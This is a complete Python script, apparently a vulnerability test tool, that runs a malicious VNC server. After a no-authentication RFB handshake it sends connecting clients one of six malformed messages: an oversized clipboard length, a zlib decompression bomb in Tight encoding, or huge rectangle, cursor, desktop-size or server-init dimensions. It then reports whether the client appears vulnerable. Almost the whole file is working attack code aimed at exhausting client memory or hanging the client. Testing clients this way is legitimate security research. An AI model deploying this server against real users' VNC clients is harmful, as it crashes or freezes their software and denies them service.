#!/usr/bin/env python3
# Usage: python3 vnc-malicious-server.py HOST PORT [ATTACK] [EXPANDED_MB]

import socket
import struct
import sys
import zlib


ATTACKS = ("cut-text", "tight", "raw-rectangle", "cursor", "desktop-size", "server-init")
FRAMEBUFFER_SIZE = 64


def read_exact(sock: socket.socket, size: int) -> bytes:
    data = bytearray()
    while len(data) < size:
        chunk = sock.recv(size - len(data))
        if not chunk:
            raise ConnectionError("VNC client disconnected during the handshake")
        data += chunk
    return bytes(data)


def server_init(width=FRAMEBUFFER_SIZE, height=FRAMEBUFFER_SIZE) -> bytes:
    name = b"malicious VNC server"
    pixel_format = (32, 24, 0, 1, 255, 255, 255, 16, 8, 0, 0, 0, 0)
    return struct.pack("!HHBBBBHHHBBBBBBI", width, height, *pixel_format, len(name)) + name


def compact_length(size: int) -> bytes:
    if size < 128:
        return struct.pack("!B", size)
    if size < 16383:
        return struct.pack("!BB", 0x80 | (size & 0x7F), size >> 7)
    if size < 2**21:
        return struct.pack("!BBB", 0x80 | (size & 0x7F), 0x80 | ((size >> 7) & 0x7F), size >> 14)
    raise ValueError("compressed Tight payload is too large")


def tight_bomb(expanded_mb: int) -> bytes:
    compressor = zlib.compressobj()
    block = bytes(1024 * 1024)
    parts = [compressor.compress(block) for _ in range(expanded_mb)]
    parts.append(compressor.flush(zlib.Z_SYNC_FLUSH))
    compressed = b"".join(parts)
    # A 4x4 Tight rectangle needs just 48 bytes of RGB data.
    return b"\0" + compact_length(len(compressed)) + compressed


def framebuffer_update(encoding: int, width: int, height: int, body=b"") -> bytes:
    update = struct.pack("!BBH", 0, 0, 1)
    rectangle = struct.pack("!HHHHi", 0, 0, width, height, encoding)
    return update + rectangle + body


def attack_packet(attack: str, expanded_mb: int) -> bytes:
    if attack == "cut-text":
        # ServerCutText with UINT32_MAX as its declared body size.
        return struct.pack("!BBBBI", 3, 0, 0, 0, 2**32 - 1)
    if attack == "tight":
        return framebuffer_update(7, 4, 4, tight_bomb(expanded_mb))
    if attack == "raw-rectangle":
        # A vulnerable client waits for almost 16 GiB of pixels.
        return framebuffer_update(0, 65535, 65535)
    if attack == "cursor":
        # A vulnerable client waits for a similarly oversized cursor and mask.
        return framebuffer_update(-239, 65535, 65535)
    if attack == "desktop-size":
        return framebuffer_update(-223, 65535, 65535)
    raise ValueError(f"unknown attack {attack!r}")


def handshake(sock: socket.socket, attack: str) -> None:
    sock.sendall(b"RFB 003.008\n")
    if read_exact(sock, 12) != b"RFB 003.008\n":
        raise ValueError("VNC client did not negotiate RFB 3.8")
    sock.sendall(b"\x01\x01")       # one security type: None
    if read_exact(sock, 1) != b"\x01":
        raise ValueError("VNC client did not select None authentication")
    sock.sendall(struct.pack("!I", 0))
    read_exact(sock, 1)              # ClientInit shared flag
    if attack == "server-init":
        sock.sendall(server_init(65535, 65535))
    else:
        sock.sendall(server_init())


def main() -> int:
    if not 3 <= len(sys.argv) <= 5:
        print(f"Usage: {sys.argv[0]} HOST PORT [{'|'.join(ATTACKS)}] [EXPANDED_MB]", file=sys.stderr)
        return 2
    host = sys.argv[1]
    port = int(sys.argv[2])
    attack = sys.argv[3] if len(sys.argv) >= 4 else "cut-text"
    expanded_mb = int(sys.argv[4]) if len(sys.argv) == 5 else 64
    if attack not in ATTACKS:
        raise ValueError(f"ATTACK must be one of: {', '.join(ATTACKS)}")
    if expanded_mb <= 0:
        raise ValueError("EXPANDED_MB must be greater than zero")

    with socket.socket() as listener:
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((host, port))
        listener.listen(1)
        print(f"Listening on {host}:{listener.getsockname()[1]} for the {attack!r} test")
        with listener.accept()[0] as sock:
            sock.settimeout(10)
            handshake(sock, attack)
            if attack != "server-init":
                payload = attack_packet(attack, expanded_mb)
                print(f"Sending {len(payload):,} bytes")
                sock.sendall(payload)
            try:
                while sock.recv(65536):
                    pass
            except (BrokenPipeError, ConnectionResetError):
                pass
            except socket.timeout:
                print("VNC client did not reject the malformed message (vulnerable)")
                return 1
    print("VNC client rejected the malformed message")
    return 0


if __name__ == "__main__":
    sys.exit(main())
